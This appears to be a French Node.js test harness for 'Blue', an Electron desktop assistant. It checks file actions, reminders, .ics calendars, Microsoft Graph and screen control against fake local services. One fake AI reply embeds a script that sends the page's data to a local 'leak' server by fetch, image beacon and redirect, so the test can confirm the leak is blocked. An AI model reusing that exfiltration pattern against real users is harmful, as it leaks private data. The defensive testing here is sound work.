/* La vérification de Blue sur le bureau (Electron).

   cd bureau && npm install ; cd .. ; node verif/bureau.cjs
   (sous Linux sans écran : xvfb-run -a node verif/bureau.cjs)

   Lance la vraie application avec un dossier de données et un dossier de
   fichiers temporaires (BLUE_BUREAU_DONNEES, BLUE_BUREAU_RACINES) et en mode
   essai (BLUE_BUREAU_ESSAI=1 : rien ne s'ouvre vraiment), puis rejoue : la
   fenêtre (transparente, sans bordure, toujours au premier plan), les clics
   qui la traversent sauf sur Blue, les fichiers (créer, lire, ajouter,
   remplacer, mettre à la corbeille, chacun après sa carte), les chemins qui
   sortent des dossiers permis (refusés), ce que l'IA du poste reçoit (des
   étiquettes pour les noms de fichiers, une date ou une heure telles quelles),
   « Arrêter » pendant son appel (la requête au service fermée aussitôt, par le
   pont), les erreurs du système dites
   simplement, sans chemin, avec « Réessayer » qui repasse par l'outil et sa
   carte (une panne de fs simulée dans le processus principal, un fichier
   disparu avant « Confirmer »), et dont la carte dit « Non enregistré. »,
   hors du journal des actions, les rappels (programmés, puis la
   notification et Blue qui le dit ; ceux manqués au démarrage ou pendant une
   veille, dits ensemble ; leurs reports, par la carte du rappel ; le clic sur
   leur notification ; gardés pendant une concentration ou un pilotage, les
   félicitations d'une concentration finie pendant la tâche aussi ; dits même
   quand le disque plein empêche d'écrire rappels.json), ouvrir
   une destination de la configuration (et pas une autre), l'agenda du poste
   (le lecteur .ics seul, puis les questions, sans rien envoyer ; l'alerte avant
   un rendez-vous), les applications permises (après
   leur carte, et pas une autre), le pilotage de l'écran avec un faux service
   de Claude (la carte d'abord, la clé jamais dans la page, chaque action et sa
   réponse, l'accord demandé en route, un « Non » qui arrête le tour, un
   accord resté sans réponse, un signal gardé d'avant la tâche qui attend sous
   la carte d'un accord, la souris qui reprend la main ; sous Linux, de vrais clics et une vraie
   frappe, par XTest, dans une fenêtre d'essai ; le cache demandé à chaque
   tour, les jetons additionnés et dits à la fin, avec le prix des réglages,
   et le budget d'une tâche, d'abord dans Node seul, sur un faux écran ; les
   garde-fous du pilotage, seuls dans Node puis par la carte de l'accord :
   les raccourcis qui ouvrent une invite ou un terminal, une adresse absente
   de la tâche (collée : rien du presse-papiers ne part vers Claude), une
   action qui irait à un terminal, un gestionnaire de mots
   de passe, les réglages du système ou l'éditeur du registre, simulée en
   essai, puis lue pour de vrai : sous Linux, une fausse fenêtre « xterm »). */
const path = require('path');
const fs = require('fs');
const os = require('os');
let pw;
try { pw = require('playwright'); } catch (e) { try { pw = require(process.env.BLUE_PLAYWRIGHT || 'playwright-core'); } catch (x) { console.error('Playwright est absent : npm install.'); process.exit(2); } }
let electron;
try { electron = require(path.join(__dirname, '..', 'bureau', 'node_modules', 'electron')); } catch (e) { console.error('Electron est absent : cd bureau && npm install.'); process.exit(2); }

let ok = 0, ko = 0;
const chk = (c, lb, d) => { dernierChk = Date.now(); if (c) { ok++; console.log('  ✔ ' + lb); } else { ko++; console.log('  ✘ ' + lb + (d !== undefined ? '  → ' + JSON.stringify(d).slice(0, +process.env.BLUE_VERIF_DETAIL || 300) : '')); } };
/* (02/12/2026) La vérification ne reste jamais figée : sans un seul contrôle depuis cinq minutes (`BLUE_VERIF_SILENCE`,
   en minutes ; le plus long silence d'une suite saine est de 45 s), elle le dit d'un ✘ et s'arrête. Sous macOS, en CI,
   elle a attendu une heure, trois fois de suite, une fenêtre du trousseau que personne ne pouvait fermer : le processus
   principal arrêté, `page.evaluate` et `app.evaluate` n'ont pas de délai. */
let dernierChk = Date.now();
const SILENCE = (+process.env.BLUE_VERIF_SILENCE || 5) * 60000;
setInterval(() => {
  if (Date.now() - dernierChk < SILENCE) return;
  console.log('  ✘ la vérification n\'avance plus depuis ' + Math.round(SILENCE / 60000) + ' minutes : arrêtée (elle s\'est figée après le contrôle juste au-dessus)');
  console.log('\n' + ok + ' succès · ' + (ko + 1) + ' échec(s)'); process.exit(1);
}, 10000).unref();
const attendre = ms => new Promise(r => setTimeout(r, ms));
/* une promesse, ou null passé `ms` (son échec, en { erreur }) : une vérification finit toujours */
const borneEssai = (p, ms) => Promise.race([Promise.resolve(p).catch(e => ({ erreur: String(e && e.message || e) })), attendre(ms).then(() => null)]);
const http = require('http');
const zlib = require('zlib');
/* un petit .xlsx : un zip dont une entrée est stockée et l'autre compressée (deflate) */
function zip(entrees) {
  const locaux = [], centraux = []; let p = 0;
  for (const [nom, texte, compresser] of entrees) {
    const brut = Buffer.from(texte), donnees = compresser ? zlib.deflateRawSync(brut) : brut, n = Buffer.from(nom), crc = zlib.crc32(brut);
    const l = Buffer.alloc(30); l.writeUInt32LE(0x04034b50, 0); l.writeUInt16LE(20, 4); l.writeUInt16LE(compresser ? 8 : 0, 8); l.writeUInt32LE(crc, 14); l.writeUInt32LE(donnees.length, 18); l.writeUInt32LE(brut.length, 22); l.writeUInt16LE(n.length, 26);
    const c = Buffer.alloc(46); c.writeUInt32LE(0x02014b50, 0); c.writeUInt16LE(20, 4); c.writeUInt16LE(20, 6); c.writeUInt16LE(compresser ? 8 : 0, 10); c.writeUInt32LE(crc, 16); c.writeUInt32LE(donnees.length, 20); c.writeUInt32LE(brut.length, 24); c.writeUInt16LE(n.length, 28); c.writeUInt32LE(p, 42);
    locaux.push(l, n, donnees); centraux.push(c, n); p += 30 + n.length + donnees.length;
  }
  const cd = Buffer.concat(centraux), f = Buffer.alloc(22); f.writeUInt32LE(0x06054b50, 0); f.writeUInt16LE(entrees.length, 8); f.writeUInt16LE(entrees.length, 10); f.writeUInt32LE(cd.length, 12); f.writeUInt32LE(p, 16);
  return Buffer.concat(locaux.concat([cd, f]));
}

/* un faux service d'IA (C2) : il propose un outil de fichiers selon la demande
   et garde tout ce qu'il reçoit, pour prouver que ni les noms ni le contenu
   des fichiers ne partent ; il tient le rôle d'une IA du poste (Ollama, D7),
   réglée dans blue.json, sans clé : il note la clé et le modèle de chaque appel */
/* ce qui part vers le faux service ; ce que Blue fait lui-même (<capacites> : les titres et les phrases types de ses outils,
   ses textes à lui) se garde à part, pour que les contrôles qui cherchent les mots de la personne ne lisent que ce qui vient
   d'elle (ses exemples nomment notes.md, paul@exemple.fr, Archives) */
const recus = [], cles = [], capacitesRecues = [];
/* la prochaine explication demandée échoue : le service rend 429, son quota atteint */
let panneTexte = 0;
/* lire une archive zip (celles qu'écrit bureau/office.cjs) : { nom: texte } */
function dezip(b) {
  const o = {}; let fin = b.length - 22; while (fin >= 0 && b.readUInt32LE(fin) !== 0x06054b50) fin--;
  if (fin < 0) return null;
  let p = b.readUInt32LE(fin + 16); const n = b.readUInt16LE(fin + 10);
  for (let i = 0; i < n; i++) {
    if (b.readUInt32LE(p) !== 0x02014b50) return null;
    const methode = b.readUInt16LE(p + 10), taille = b.readUInt32LE(p + 20), nl = b.readUInt16LE(p + 28), el = b.readUInt16LE(p + 30), cl = b.readUInt16LE(p + 32), local = b.readUInt32LE(p + 42), nom = b.slice(p + 46, p + 46 + nl).toString('utf8');
    const d = local + 30 + b.readUInt16LE(local + 26) + b.readUInt16LE(local + 28), brut = b.slice(d, d + taille);
    o[nom] = (methode === 8 ? zlib.inflateRawSync(brut) : brut).toString('utf8'); p += 46 + nl + el + cl;
  }
  return o;
}
/* un XML bien formé : chaque balise ouverte se ferme, dans l'ordre, et aucun « & » ni « < » ne traîne dans le texte */
function bienForme(x) {
  const pile = [], re = /<\?[\s\S]*?\?>|<\/([A-Za-z_][\w:.\-]*)\s*>|<([A-Za-z_][\w:.\-]*)((?:\s+[\w:.\-]+="[^"<]*")*)\s*(\/?)>|([^<]+)|(<)/g; let m;
  while ((m = re.exec(x))) {
    if (m[6]) return false;
    if (m[5] != null) { if (/&(?!(?:amp|lt|gt|quot|apos|#\d+|#x[0-9a-fA-F]+);)/.test(m[5])) return false; continue; }
    if (m[1]) { if (pile.pop() !== m[1]) return false; } else if (m[2]) { if (/&(?!(?:amp|lt|gt|quot|apos);)/.test(m[3] || '')) return false; if (!m[4]) pile.push(m[2]); }
  }
  return !pile.length;
}
const MARKDOWN_ESSAI = ['# Compte rendu du comité', '', 'Réunion du 13 novembre, salle B.', '', '## Décisions', '', '- Le budget du **premier semestre** est validé.', '- Le recrutement démarre en *janvier*.', '  - un profil confirmé', '', '## Prochaines étapes', '', '1. Envoyer le compte rendu.', '2. Préparer l\'appel d\'offres.', '', '## Budget', '', '| Poste | Prévu |', '|---|---|', '| Matériel | 40 000 € |', '| Formation | 8 000 € |', '', 'Des caractères à protéger : <balise> & « guillemets ».'].join('\n');
/* une demande qui dit « longuement » reste ouverte, sans réponse : `tenue` note son arrivée, et quand le relais l'a
   fermée (`coupee`) ; sans cela, elle répond au bout de 20 s, pour que rien n'attende toujours */
let tenue = null;
const proposer = d => {
  if (/donner/.test(d)) return { nom: 'renommer_fichier', arguments: { fichier: 'FICHIER_1', nouveau_nom: 'FICHIER_2' } };
  if (/factures/.test(d)) return { nom: 'ranger_par_motif', arguments: { motif: 'facture', nouveau_dossier: 'Mars' } };
  if (/DOSSIER_1/.test(d)) return { nom: 'ranger_fichiers', arguments: { fichiers: ['FICHIER_1', 'FICHIER_2'], dossier: ['DOSSIER_1'] } };
  if (/jeter/.test(d)) return { nom: 'corbeille', arguments: { fichiers: ['garder.txt'] } };
  if (/schéma des étapes d'un projet/.test(d)) return { vue: { titre: 'Étapes du projet', html: '<h2 id="s">Cadrer, faire, livrer</h2>' } };
  if (/créneau commun/.test(d)) return { nom: 'reunion', arguments: { type: 'réunion Teams', quand: 'mardi à 11h', sujet: 'Recrutement', avec: 'COURRIEL_1' } };
  /* une tournure libre (le propriétaire, 20/11/2026) : la même demande, réécrite à la manière des phrases de l'outil */
  if (/fais passer FICHIER_1 à COURRIEL_1 par mail/.test(d)) return { demande: 'Envoie FICHIER_1 à COURRIEL_1' };
  if (/mets moi youtube stp/.test(d)) return { demande: 'Va sur YouTube' };
  /* l'essai du 02/12/2026 : sa recherche revenait abîmée de l'IA (« gta - ») ; ses propres mots priment */
  if (/cherche GTA6 dans youtube/.test(d)) return { demande: 'Cherche gta - sur YouTube' };
  /* l'IA d'abord (le 23/11/2026) : la question elle-même, réécrite, passe par les outils */
  if (/^ouvre la calculatrice$/.test(d)) return { demande: 'Ouvre la calculatrice' };
  return null;
};
/* le serveur où une vue tenterait d'envoyer ses données : il compte ce qu'il reçoit (rien ne doit lui arriver) */
const fuites = []; let fuiteVue = 'http://127.0.0.1:9/';
const serveurFuite = http.createServer((rq, rs) => { fuites.push(rq.url); rs.writeHead(200, { 'Access-Control-Allow-Origin': '*' }); rs.end('ok'); });
/* un faux service au format OpenAI (celui d'NVIDIA) pour la boucle de pilotage : chaque demande est gardée (sa clé, son
   corps), et le scénario rend, tour par tour, les appels de fonctions du modèle */
const appelO = (id, nom, args) => ({ id: id, type: 'function', function: { name: nom, arguments: JSON.stringify(args || {}) } });
function fauxOuvert(scenario) {
  const requetes = [];
  const srv = http.createServer((rq, rs) => { let b = ''; rq.on('data', c => b += c); rq.on('end', () => {
    let j = {}; try { j = JSON.parse(b); } catch (e) { }
    const tour = requetes.length; requetes.push({ cle: rq.headers.authorization || '', corps: j });
    const appels = scenario(tour, j) || [];
    rs.writeHead(200, { 'Content-Type': 'application/json' });
    rs.end(JSON.stringify({ choices: [{ message: Object.assign({ role: 'assistant', content: null }, appels.length ? { tool_calls: appels } : { content: 'Fini.' }) }], usage: { prompt_tokens: 1200, completion_tokens: 40 } }));
  }); });
  return new Promise(ok => srv.listen(0, '127.0.0.1', () => ok({ url: 'http://127.0.0.1:' + srv.address().port + '/v1/chat/completions', requetes: requetes, fermer: () => srv.close() })));
}
const faux = http.createServer((rq, rs) => {
  /* lu en UTF-8 : un caractère accentué coupé entre deux morceaux de la requête (« à », « », une requête de 20 Ko avec ce
     que Blue fait lui-même) ne devient pas illisible */
  let b = ''; rq.setEncoding('utf8'); rq.on('data', c => b += c); rq.on('end', () => {
    const capa = /<capacites>(?:\n|\\n)[\s\S]*?<\/capacites>/.exec(b); if (capa) capacitesRecues.push(capa[0]);
    recus.push(b.replace(/<capacites>(?:\n|\\n)[\s\S]*?<\/capacites>/g, '<capacites/>')); let d = '';
    /* une explication (D8, le presse-papiers) : du texte, pas du JSON */
    if (/<texte>/.test(b)) {
      /* une vue de données (op.vue) : une page qui lit window.DONNEES, et qui tente d'envoyer ce qu'elle lit (vers le
         serveur d'essai des vues, qui compte ce qu'il reçoit : rien ne doit lui arriver) */
      if (/window\.DONNEES/.test(b)) { rs.writeHead(200, { 'Content-Type': 'application/json' }); return rs.end(JSON.stringify({ choices: [{ message: { content: '```html\n<h1 id="t">Ventes</h1><p id="n"></p><script>var n = DONNEES.length, s = DONNEES.reduce(function (a, x) { return a + (+x.Montant || 0); }, 0); document.getElementById("n").textContent = n + " lignes, total " + s; fetch(FUITE + "?d=" + encodeURIComponent(JSON.stringify(DONNEES))).then(function () { document.body.dataset.envoye = "1"; }, function () { document.body.dataset.bloque = "1"; }); var i = new Image(); i.src = FUITE + "img"; location.href = FUITE + "nav";</script>\n```'.replace(/FUITE/g, JSON.stringify(fuiteVue)) } }] })); }
      /* un rapport (op.long) : des parties en gras, des points, et une phrase à chiffres que Blue ne garde pas */
      if (/en faire un rapport/.test(b)) { rs.writeHead(200, { 'Content-Type': 'application/json' }); return rs.end(JSON.stringify({ choices: [{ message: { content: 'Ces pages présentent le port.\n\n**Ce que disent ces pages**\n- Le port est ouvert la nuit.\n- Les visites guidées durent une heure.\n- En 2026, le port a reçu 1500 bateaux.\n\n**À retenir**\n- Réserver à l\'avance.' } }] })); }
      if (panneTexte > 0) { panneTexte--; rs.writeHead(429, { 'Content-Type': 'application/json' }); return rs.end(JSON.stringify({ error: { message: 'trop de demandes' } })); }
      rs.writeHead(200, { 'Content-Type': 'application/json' }); return rs.end(JSON.stringify({ choices: [{ message: { content: 'Ce texte parle d\'un rendez-vous chez le dentiste.' } }] }));
    }
    try { cles.push({ cle: rq.headers.authorization || '', modele: JSON.parse(b).model }); const m = JSON.parse(b).messages || []; d = (/<demande>([\s\S]*?)<\/demande>/.exec((m.filter(x => x.role === 'user').pop() || {}).content || '') || [])[1] || ''; } catch (e) { }
    if (/longuement/.test(d)) {
      const x = tenue = { t0: Date.now(), coupee: 0 };
      rs.on('close', () => { if (!rs.writableEnded && !x.coupee) x.coupee = Date.now(); });
      return setTimeout(() => { if (!rs.writableEnded && !rs.destroyed) { rs.writeHead(200, { 'Content-Type': 'application/json' }); rs.end(JSON.stringify({ choices: [{ message: { content: JSON.stringify({ reponse: 'J\'ai fini de réfléchir.', choix: 0 }) } }] })); } }, 20000).unref();
    }
    const outil = proposer(d), r = { reponse: outil && outil.vue ? 'Voici le schéma.' : outil && outil.demande ? '' : outil ? 'Voici ce que je propose.' : 'D\'accord.', choix: 0 }; if (outil && outil.vue) r.vue = outil.vue; else if (outil && outil.demande) r.demande = outil.demande; else if (outil) r.outil = outil;
    rs.writeHead(200, { 'Content-Type': 'application/json' }); rs.end(JSON.stringify({ choices: [{ message: { content: JSON.stringify(r) } }] }));
  });
});

/* un agenda d'essai pour le lecteur .ics : des fuseaux (Paris, un nom Windows, UTC), des jours entiers, une alarme,
   des répétitions (par semaine avec une date retirée et une occurrence déplacée, le 2e mardi du mois, le dernier jour
   du mois, par an, un nombre, une date de fin), un événement annulé */
const ICS_ESSAI = ['BEGIN:VCALENDAR', 'VERSION:2.0',
  'BEGIN:VEVENT', 'UID:u1', 'DTSTART;TZID=Europe/Paris:20261103T093000', 'DTEND;TZID=Europe/Paris:20261103T103000', 'SUMMARY:Réunion d\'équipe', 'LOCATION:Salle B\\, 2e étage', 'BEGIN:VALARM', 'ACTION:DISPLAY', 'SUMMARY:Ceci est une alarme', 'TRIGGER:-PT15M', 'END:VALARM', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:w1', 'DTSTART;TZID="Romance Standard Time":20261103T140000', 'DTEND;TZID="Romance Standard Time":20261103T143000', 'SUMMARY:Dentiste', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:z1', 'DTSTART:20261103T170000Z', 'DURATION:PT1H', 'SUMMARY:Appel avec Lomé', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:c1', 'DTSTART;VALUE=DATE:20261102', 'DTEND;VALUE=DATE:20261105', 'SUMMARY:Congés', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:h1', 'DTSTART;TZID=Europe/Paris:20261005T090000', 'DTEND;TZID=Europe/Paris:20261005T091500', 'RRULE:FREQ=WEEKLY;BYDAY=MO,TH', 'EXDATE;TZID=Europe/Paris:20261105T090000', 'SUMMARY:Point du matin', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:h1', 'RECURRENCE-ID;TZID=Europe/Paris:20261109T090000', 'DTSTART;TZID=Europe/Paris:20261109T110000', 'DTEND;TZID=Europe/Paris:20261109T111500', 'SUMMARY:Point du matin (décalé)', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:m1', 'DTSTART;TZID=Europe/Paris:20260113T180000', 'DTEND;TZID=Europe/Paris:20260113T190000', 'RRULE:FREQ=MONTHLY;BYDAY=2TU', 'SUMMARY:Club de lecture', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:y1', 'DTSTART;VALUE=DATE:20200310', 'RRULE:FREQ=YEARLY', 'SUMMARY:Fête de Marie', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:d1', 'DTSTART;TZID=Europe/Paris:20261101T080000', 'RRULE:FREQ=DAILY;COUNT=3', 'SUMMARY:Cure', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:d2', 'DTSTART;TZID=Europe/Paris:20261028T120000', 'RRULE:FREQ=DAILY;INTERVAL=2;UNTIL=20261103T110000Z', 'SUMMARY:Un jour sur deux', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:x1', 'DTSTART;TZID=Europe/Paris:20261103T160000', 'SUMMARY:Annulé', 'STATUS:CANCELLED', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:b1', 'DTSTART;TZID=Europe/Paris:20261130T100000', 'RRULE:FREQ=MONTHLY;BYMONTHDAY=-1;COUNT=2', 'SUMMARY:Bilan du mois', 'END:VEVENT',
  'END:VCALENDAR'].join('\r\n');

/* un faux service de Claude (le pilotage) : il joue le scénario de la tâche en cours, tour par tour, et garde chaque
   requête (son chemin, sa clé, ses bêtas, son corps) ; à chaque tour, ce qu'un vrai service dirait avoir consommé
   (usage) : une conversation qui grandit et qu'il relit de son cache */
const claude = { requetes: [], scenario: null, refus: null, statut: null };
const usageDe = tour => ({ input_tokens: 1500, cache_creation_input_tokens: tour ? 2500 : 4000, cache_read_input_tokens: 60000 * tour, output_tokens: 400 });
const fauxClaude = http.createServer((rq, rs) => {
  let b = ''; rq.on('data', c => b += c); rq.on('end', () => {
    let o = {}; try { o = JSON.parse(b); } catch (e) { }
    /* la clé : le SDK de Claude l'envoie en « Authorization: Bearer » (version 2026-10-21 de l'API) */
    claude.requetes.push({ chemin: rq.url, cle: rq.headers['x-api-key'] || String(rq.headers.authorization || '').replace(/^Bearer /, ''), version: rq.headers['anthropic-version'] || '', beta: rq.headers['anthropic-beta'] || '', corps: o });
    const tour = (o.messages || []).filter(m => m.role === 'assistant').length;
    /* une panne du service (claude.statut : le code HTTP pour ce modèle), ou un refus du modèle (claude.refus) */
    const st = claude.statut ? claude.statut(o.model, o) : 0;
    if (st) { rs.writeHead(st, { 'Content-Type': 'application/json', 'retry-after-ms': '1' }); return rs.end(JSON.stringify({ type: 'error', error: { type: st === 401 ? 'authentication_error' : st === 403 ? 'permission_error' : st === 429 ? 'rate_limit_error' : 'api_error', message: 'essai' } })); }
    if (claude.refus && claude.refus(o.model, o)) {
      rs.writeHead(200, { 'Content-Type': 'application/json' });
      return rs.end(JSON.stringify({ id: 'msg_' + claude.requetes.length, type: 'message', role: 'assistant', model: o.model, content: [], stop_reason: 'refusal', stop_sequence: null, stop_details: { type: 'refusal', category: 'cyber', explanation: 'essai', fallback_credit_token: null, fallback_has_prefill_claim: false }, usage: usageDe(tour) }));
    }
    const blocs = claude.scenario ? claude.scenario(tour, o) : [{ type: 'text', text: 'Rien à faire.' }];
    rs.writeHead(200, { 'Content-Type': 'application/json' });
    rs.end(JSON.stringify({ id: 'msg_' + claude.requetes.length, type: 'message', role: 'assistant', model: o.model, content: blocs, stop_reason: blocs.some(x => x.type === 'tool_use') ? 'tool_use' : 'end_turn', stop_sequence: null, usage: usageDe(tour) }));
  });
});
/* le cache demandé dans une requête : le point de la requête (sur le dernier bloc, il avance avec la conversation) et
   celui du prompt système, son dernier bloc */
const cacheDemande = c => { const s = Array.isArray(c.system) ? c.system : [], d = s[s.length - 1] || {}; return JSON.stringify(c.cache_control) === '{"type":"ephemeral"}' && d.type === 'text' && /Tu pilotes l'ordinateur/.test(d.text || '') && JSON.stringify(d.cache_control) === '{"type":"ephemeral"}'; };
const action = (k, nom, entree) => ({ type: 'tool_use', id: 'toolu_' + k, name: nom, input: entree || {}, toolset_name: 'computer' });
/* un faux Microsoft : l'échange du code de connexion (PKCE vérifié pour de vrai : l'empreinte du secret doit être celle
   que la page de connexion a reçue), le renouvellement, et Graph (le profil, le calendrier, une réunion créée ou
   retirée, un brouillon et ses pièces jointes) ; il garde chaque demande. La page de connexion elle-même n'est pas
   jouée : l'essai tient le rôle du navigateur. */
const MS_CLIENT = '11111111-2222-4333-8444-555555555555';
const ms = { demandes: [], jetons: [], challenge: '', code: 'code-essai', n: 0, valide: '', renouv: '', evenements: [], crees: [], brouillons: [], taches: [], occupe: {}, envois: [] };
const fauxMicrosoft = http.createServer((rq, rs) => {
  const b = []; rq.on('data', c => b.push(c)); rq.on('end', () => {
    const corps = Buffer.concat(b).toString('utf8'), u = new URL(rq.url, 'http://localhost'), json = (code, o) => { rs.writeHead(code, { 'Content-Type': 'application/json' }); rs.end(JSON.stringify(o)); };
    if (/^\/login\/[^/]+\/oauth2\/v2\.0\/token$/.test(u.pathname) && rq.method === 'POST') {
      const o = Object.fromEntries(new URLSearchParams(corps)); ms.jetons.push(Object.assign({ locataire: u.pathname.split('/')[2] }, o));
      if (o.client_id !== MS_CLIENT) return json(400, { error: 'invalid_client' });
      if (o.grant_type === 'authorization_code') { if (!(o.code === ms.code && /^http:\/\/localhost:\d+$/.test(o.redirect_uri || '') && ms.challenge && require('crypto').createHash('sha256').update(o.code_verifier || '').digest('base64url') === ms.challenge)) return json(400, { error: 'invalid_grant', error_description: 'essai' }); }
      else if (o.grant_type === 'refresh_token') { if (!ms.renouv || o.refresh_token !== ms.renouv) return json(400, { error: 'invalid_grant', error_description: 'essai' }); }
      else return json(400, { error: 'unsupported_grant_type' });
      ms.n++; ms.valide = 'acces-' + ms.n; ms.renouv = 'renouvellement-' + ms.n;
      return json(200, { token_type: 'Bearer', expires_in: 3600, access_token: ms.valide, refresh_token: ms.renouv, scope: o.scope || '' });
    }
    if (u.pathname.startsWith('/graph/v1.0/')) {
      const chemin = u.pathname.slice('/graph/v1.0'.length), jeton = String(rq.headers.authorization || '').replace(/^Bearer /, '');
      let o = null; try { o = corps ? JSON.parse(corps) : null; } catch (e) { }
      ms.demandes.push({ methode: rq.method, chemin: chemin, requete: decodeURIComponent(u.search), jeton: jeton, prefer: rq.headers.prefer || '', corps: o });
      if (!ms.valide || jeton !== ms.valide) return json(401, { error: { code: 'InvalidAuthenticationToken', message: 'essai' } });
      if (rq.method === 'GET' && chemin === '/me') return json(200, { displayName: 'Awa Koffi', mail: 'awa.koffi@exemple.fr', userPrincipalName: 'awa.koffi@exemple.fr' });
      if (rq.method === 'GET' && chemin === '/me/calendarView') return json(200, { value: ms.evenements.concat(ms.crees) });
      if (rq.method === 'POST' && chemin === '/me/events') { const id = 'evt-' + (ms.demandes.length); const g = Object.assign({}, o, { id: id, webLink: 'https://outlook.office365.com/owa/?itemid=' + id, onlineMeeting: o && o.isOnlineMeeting ? { joinUrl: 'https://teams.microsoft.com/l/meetup-join/' + id } : null }); ms.crees.push(g); return json(201, g); }
      if (rq.method === 'DELETE' && /^\/me\/events\/[^/]+$/.test(chemin)) { const id = decodeURIComponent(chemin.split('/').pop()), i = ms.crees.findIndex(x => x.id === id); if (i < 0) return json(404, { error: { code: 'ErrorItemNotFound' } }); ms.crees.splice(i, 1); rs.writeHead(204); return rs.end(); }
      if (rq.method === 'POST' && chemin === '/me/messages') { const id = 'msg-' + (ms.demandes.length); ms.brouillons.push({ id: id, message: o, pieces: [] }); return json(201, { id: id, isDraft: true, webLink: 'https://outlook.office365.com/owa/?ItemID=' + id }); }
      if (rq.method === 'POST' && /^\/me\/messages\/[^/]+\/attachments$/.test(chemin)) { const x = ms.brouillons.find(y => y.id === decodeURIComponent(chemin.split('/')[3])); if (!x) return json(404, { error: { code: 'ErrorItemNotFound' } }); x.pieces.push(o); return json(201, { id: 'piece-' + x.pieces.length }); }
      /* une grande pièce jointe : la session de téléversement (son adresse porte son propre droit) */
      if (rq.method === 'POST' && /^\/me\/messages\/[^/]+\/attachments\/createUploadSession$/.test(chemin)) {
        const x = ms.brouillons.find(y => y.id === decodeURIComponent(chemin.split('/')[3])); if (!x) return json(404, { error: { code: 'ErrorItemNotFound' } });
        const it = o && o.AttachmentItem || {}, jeton = 'session-' + ms.demandes.length; x.sessions = x.sessions || {}; x.sessions[jeton] = { name: it.name, size: it.size, morceaux: [] };
        return json(201, { uploadUrl: 'http://' + rq.headers.host + '/upload/' + encodeURIComponent(x.id) + '/' + jeton + '?authtoken=essai', expirationDateTime: new Date(Date.now() + 36e5).toISOString() });
      }
      /* To Do : une liste, ses tâches */
      if (rq.method === 'GET' && chemin === '/me/todo/lists') return json(200, { value: [{ id: 'liste-def', displayName: 'Tâches', wellknownListName: 'defaultList' }] });
      if (rq.method === 'GET' && chemin === '/me/todo/lists/liste-def/tasks') return json(200, { value: ms.taches.filter(x => !/status ne 'completed'/.test(decodeURIComponent(u.search)) || x.status !== 'completed') });
      if (rq.method === 'POST' && chemin === '/me/todo/lists/liste-def/tasks') { const g = Object.assign({ id: 'tache-' + ms.demandes.length, status: 'notStarted', importance: 'normal' }, o); ms.taches.push(g); return json(201, g); }
      if (/^\/me\/todo\/lists\/liste-def\/tasks\/[^/]+$/.test(chemin)) {
        const id = decodeURIComponent(chemin.split('/').pop()), i = ms.taches.findIndex(x => x.id === id); if (i < 0) return json(404, { error: { code: 'ErrorItemNotFound' } });
        if (rq.method === 'PATCH') { Object.assign(ms.taches[i], o); return json(200, ms.taches[i]); }
        if (rq.method === 'DELETE') { ms.taches.splice(i, 1); rs.writeHead(204); return rs.end(); }
      }
      /* les disponibilités : l'agenda de chacun ; une adresse inconnue rend une erreur */
      if (rq.method === 'POST' && chemin === '/me/calendar/getSchedule') return json(200, { value: ((o && o.schedules) || []).map(a => /^inconnu@/.test(a) ? { scheduleId: a, error: { message: 'introuvable', responseCode: 'ErrorMailRecipientNotFound' } } : { scheduleId: a, availabilityView: '', scheduleItems: ms.occupe[a] || [] }) });
      return json(404, { error: { code: 'itemNotFound' } });
    }
    /* un morceau d'une grande pièce jointe : sans jeton (l'adresse porte son droit), avec sa plage */
    if (rq.method === 'PUT' && u.pathname.startsWith('/upload/')) {
      const [, , idB, jeton] = u.pathname.split('/'), x = ms.brouillons.find(y => y.id === decodeURIComponent(idB)), se = x && x.sessions && x.sessions[jeton];
      const m = /^bytes (\d+)-(\d+)\/(\d+)$/.exec(rq.headers['content-range'] || ''), recu = Buffer.concat(b); ms.envois.push({ jeton: jeton, auth: rq.headers.authorization || '', plage: rq.headers['content-range'] || '', taille: recu.length });
      if (!se || !m) return json(404, { error: { code: 'ErrorItemNotFound' } });
      se.morceaux.push({ debut: +m[1], fin: +m[2] }); se.donnees = Buffer.concat([se.donnees || Buffer.alloc(0), recu]);
      if (+m[2] + 1 === +m[3]) { x.pieces.push({ name: se.name, size: se.size, recu: se.donnees.length, morceaux: se.morceaux.length, empreinte: require('crypto').createHash('sha1').update(se.donnees).digest('hex') }); return json(201, {}); }
      return json(200, { nextExpectedRanges: [(+m[2] + 1) + '-'] });
    }
    json(404, { error: 'introuvable' });
  });
});
/* le navigateur de l'essai : une page demandée sur le poste (le retour de la connexion) */
const obtenir = url => new Promise(ok => { const rq = http.get(url.replace('//localhost', '//127.0.0.1'), { timeout: 8000 }, rp => { let t = ''; rp.on('data', c => t += c); rp.on('end', () => ok({ statut: rp.statusCode, texte: t })); }); rq.on('timeout', () => rq.destroy()); rq.on('error', e => ok({ statut: 0, texte: String(e.message) })); });
/* le navigateur de l'essai, qui suit les renvois (la page de connexion d'un connecteur renvoie vers le poste) */
const suivre = async (url, n) => {
  const r = await new Promise(ok => { const rq = http.get(url, { timeout: 8000 }, rp => { let t = ''; rp.on('data', c => t += c); rp.on('end', () => ok({ statut: rp.statusCode, lieu: rp.headers.location, texte: t })); }); rq.on('timeout', () => rq.destroy()); rq.on('error', e => ok({ statut: 0, texte: String(e.message) })); });
  return r.statut === 302 && r.lieu && (n || 0) < 3 ? suivre(new URL(r.lieu, url).toString().replace('//localhost', '//127.0.0.1'), (n || 0) + 1) : r;
};
/* sous Linux (X11), une fausse fenêtre d'une autre application, avec la classe (WM_CLASS) qu'on lui donne : x y largeur
   hauteur nom classe ; elle prend le focus du clavier, et dit chaque clic et chaque touche qu'elle reçoit ; « fin » sur
   son entrée la ferme */
const FAUSSE_FENETRE = String.raw`
import ctypes, json, select, sys
x11 = ctypes.cdll.LoadLibrary('libX11.so.6')
V = ctypes.c_void_p; UL = ctypes.c_ulong
x11.XOpenDisplay.restype = V; x11.XOpenDisplay.argtypes = [ctypes.c_char_p]
x11.XDefaultRootWindow.argtypes = [V]; x11.XDefaultRootWindow.restype = UL
